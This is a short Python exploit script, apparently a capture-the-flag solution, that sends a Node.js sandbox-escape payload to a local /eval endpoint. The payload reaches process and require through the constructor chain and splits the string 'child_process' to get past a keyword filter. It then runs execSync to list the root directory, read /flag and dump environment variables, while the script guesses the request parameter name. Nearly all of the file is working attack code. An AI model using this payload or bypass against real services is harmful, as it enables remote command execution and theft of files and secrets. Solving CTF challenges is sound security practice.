import requests
import json

# 1. 配置目标
HOST = '127.0.0.1'
PORT = 62347
URL = f"http://{HOST}:{PORT}/eval"  # 目标锁定 /eval

# 2. 构造 Payload (Node.js 沙箱逃逸 + 关键词绕过)
# 解释：
# 1. this.constructor.constructor('return process')() -> 拿到 process 对象
# 2. .mainModule.require -> 拿到 require 函数
# 3. 'chi'+'ld_process' -> 拼接字符串，绕过服务器对 "child" 单词的检测
# 4. execSync -> 执行系统命令
payload = """
(function(){
    try {
        var p = this.constructor.constructor('return process')();
        var req = p.mainModule.require;
        var cp = req('chi'+'ld_process'); 
        return cp.execSync('ls -la /; echo "---SPLIT---"; cat /flag; env').toString();
    } catch(e) {
        return "Error: " + e.toString();
    }
})()
"""

# 3. 尝试不同的参数名 (盲猜)
# 最可能的是 'code'，但也可能是 'cmd' 或 'expr'
params_to_try = ['code', 'cmd', 'script']

print(f"[*] 目标接口: {URL}")
print("[*] 正在尝试发送 Payload...")

for param in params_to_try:
    try:
        # 构造 JSON 数据
        data = {param: payload}
        headers = {'Content-Type': 'application/json'}
        
        print(f"\n[?] 尝试参数名: {param}")
        res = requests.post(URL, json=data, headers=headers, timeout=5)
        
        print(f"[+] 状态码: {res.status_code}")
        
        # 如果状态码是 200，说明参数名猜对了
        if res.status_code == 200:
            print("[!] 响应成功！结果如下：")
            print("=" * 50)
            print(res.text.strip())
            print("=" * 50)
            
            if "BITs2CTF" in res.text:
                print("\n[🎉] 恭喜！拿到 Flag 了！")
            break
        else:
            print(f"[-] 响应: {res.text[:100]}")
            
    except Exception as e:
        print(f"[-] 请求出错: {e}")